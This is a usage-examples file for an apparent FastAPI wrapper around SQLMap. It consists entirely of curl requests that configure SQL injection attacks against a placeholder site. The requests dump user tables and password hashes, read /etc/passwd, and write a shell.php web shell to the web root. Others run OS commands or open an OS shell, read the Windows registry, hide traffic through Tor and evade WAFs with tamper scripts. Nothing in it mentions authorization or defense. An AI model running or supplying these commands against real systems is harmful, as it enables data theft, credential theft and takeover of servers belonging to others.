# SQLMap FastAPI Complete - Usage Examples

# ============================================
# 1. BASIC SCANNING
# ============================================

# Simple URL test
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "general": {"batch": true}
  }'

# Test with specific level/risk
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "detection": {"level": 3, "risk": 2},
    "general": {"batch": true}
  }'

# ============================================
# 2. REQUEST CUSTOMIZATION
# ============================================

# POST data injection test
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/login.php"},
    "request": {
      "method": "POST",
      "data": "username=admin&password=test"
    },
    "general": {"batch": true}
  }'

# With custom headers
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/api/users"},
    "request": {
      "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
      "headers": {
        "Authorization": "Bearer token123",
        "X-API-Key": "secret-key"
      }
    },
    "general": {"batch": true}
  }'

# Cookie-based testing
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/profile.php?id=1"},
    "request": {
      "cookie": "PHPSESSID=abc123; user=admin"
    },
    "general": {"batch": true}
  }'

# HTTP authentication
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/secure.php?id=1"},
    "request": {
      "auth_type": "Basic",
      "auth_cred": "username:password"
    },
    "general": {"batch": true}
  }'

# ============================================
# 3. INJECTION TECHNIQUES
# ============================================

# Boolean-based blind only
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "technique": {"technique": "B"},
    "general": {"batch": true}
  }'

# Error-based only
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "technique": {"technique": "E"},
    "general": {"batch": true}
  }'

# Union-based only
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "technique": {"technique": "U", "union_cols": "8-16"},
    "general": {"batch": true}
  }'

# Time-based blind with custom delay
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "technique": {"technique": "T", "time_sec": 10},
    "general": {"batch": true}
  }'

# ============================================
# 4. SPECIFIC PARAMETER TESTING
# ============================================

# Test only specific parameter
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1&name=john"},
    "injection": {
      "testparameter": ["id"]
    },
    "general": {"batch": true}
  }'

# Skip testing certain parameters
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1&csrf=token"},
    "injection": {
      "skip": ["csrf"]
    },
    "general": {"batch": true}
  }'

# Test cookie parameters
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "request": {
      "cookie": "id=123*"
    },
    "injection": {
      "testparameter": ["id"]
    },
    "general": {"batch": true}
  }'

# ============================================
# 5. DATABASE ENUMERATION
# ============================================

# Enumerate databases
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "enumeration": {"dbs": true},
    "general": {"batch": true}
  }'

# Enumerate tables
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "enumeration": {
      "tables": true,
      "database": "myapp"
    },
    "general": {"batch": true}
  }'

# Enumerate columns
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "enumeration": {
      "columns": true,
      "database": "myapp",
      "table": "users"
    },
    "general": {"batch": true}
  }'

# Dump specific table
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "enumeration": {
      "dump": true,
      "database": "myapp",
      "table": "users"
    },
    "general": {"batch": true}
  }'

# Get banner
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "enumeration": {"banner": true},
    "general": {"batch": true}
  }'

# Get current user
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "enumeration": {"current_user": true},
    "general": {"batch": true}
  }'

# Enumerate users and passwords
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "enumeration": {
      "users": true,
      "passwords": true
    },
    "general": {"batch": true}
  }'

# Get everything
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "enumeration": {"get_all": true},
    "general": {"batch": true}
  }'

# ============================================
# 6. ADVANCED INJECTION
# ============================================

# Custom prefix/suffix
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "injection": {
      "prefix": "\") AND (\"",
      "suffix": "\")"
    },
    "general": {"batch": true}
  }'

# With tamper scripts
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "injection": {
      "tamper": ["space2comment", "between"]
    },
    "general": {"batch": true}
  }'

# Force specific DBMS
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "injection": {
      "dbms": "MySQL",
      "os": "Linux"
    },
    "general": {"batch": true}
  }'

# ============================================
# 7. DETECTION OPTIONS
# ============================================

# Custom True string detection
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "detection": {
      "string": "Welcome",
      "level": 2,
      "risk": 2
    },
    "general": {"batch": true}
  }'

# Custom HTTP code detection
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "detection": {
      "code": 200,
      "level": 1
    },
    "general": {"batch": true}
  }'

# Regex-based detection
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "detection": {
      "regexp": "^Welcome.*Admin",
      "level": 3
    },
    "general": {"batch": true}
  }'

# ============================================
# 8. OPTIMIZATION
# ============================================

# Enable all optimizations
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "optimization": {
      "optimize": true,
      "threads": 5
    },
    "general": {"batch": true}
  }'

# With prediction
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "optimization": {
      "keep_alive": true,
      "predict_output": true,
      "threads": 3
    },
    "general": {"batch": true}
  }'

# ============================================
# 9. PROXY & ANONYMITY
# ============================================

# With proxy
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "request": {
      "proxy": "http://127.0.0.1:8080"
    },
    "general": {"batch": true}
  }'

# With Tor
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "request": {
      "tor": true,
      "check_tor": true,
      "tor_type": "SOCKS5"
    },
    "general": {"batch": true}
  }'

# ============================================
# 10. FILE SYSTEM ACCESS
# ============================================

# Read file from target
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "file_system": {
      "file_read": "/etc/passwd"
    },
    "general": {"batch": true}
  }'

# Write file to target
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "file_system": {
      "file_write": "/local/path/shell.php",
      "file_dest": "/var/www/html/shell.php"
    },
    "general": {"batch": true}
  }'

# ============================================
# 11. OS ACCESS
# ============================================

# Execute OS command
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "os_access": {
      "os_cmd": "whoami"
    },
    "general": {"batch": true}
  }'

# OS shell
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "os_access": {
      "os_shell": true
    },
    "general": {"batch": true}
  }'

# ============================================
# 12. WINDOWS REGISTRY
# ============================================

# Read registry
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "registry": {
      "reg_read": true,
      "reg_key": "HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows"
    },
    "general": {"batch": true}
  }'

# ============================================
# 13. DIRECT DATABASE CONNECTION
# ============================================

# Direct MySQL connection
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {
      "direct": "mysql://admin:password@192.168.1.10:3306/mydb"
    },
    "enumeration": {"dbs": true},
    "general": {"batch": true}
  }'

# ============================================
# 14. REQUEST FILE
# ============================================

# Use saved HTTP request
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {
      "requestfile": "/path/to/request.txt"
    },
    "general": {"batch": true}
  }'

# ============================================
# 15. UTILITY ENDPOINTS
# ============================================

# Health check
curl http://localhost:8000/health

# List tamper scripts
curl -X POST http://localhost:8000/list-tampers

# Check dependencies
curl http://localhost:8000/check-dependencies

# Upload request file
curl -F "file=@request.txt" http://localhost:8000/upload-request

# ============================================
# 16. ADVANCED SCENARIOS
# ============================================

# Complete enumeration with optimization
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "detection": {"level": 5, "risk": 3},
    "optimization": {"threads": 8, "keep_alive": true},
    "enumeration": {
      "dbs": true,
      "tables": true,
      "columns": true,
      "dump": true,
      "current_user": true,
      "banner": true
    },
    "general": {"batch": true, "verbose": 2}
  }'

# Blind SQL injection with safety
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "technique": {"technique": "BT", "time_sec": 7},
    "request": {
      "safe_url": "http://target.com/safe.php",
      "safe_freq": 5
    },
    "detection": {"level": 2, "risk": 1},
    "general": {"batch": true}
  }'

# WAF bypass with tamper
curl -X POST "http://localhost:8000/scan" \
  -H "Content-Type: application/json" \
  -d '{
    "target": {"url": "http://target.com/page.php?id=1"},
    "injection": {
      "tamper": ["space2comment", "between", "randomcase"]
    },
    "request": {
      "random_agent": true,
      "delay": 0.5
    },
    "general": {
      "batch": true,
      "skip_waf": false
    }
  }'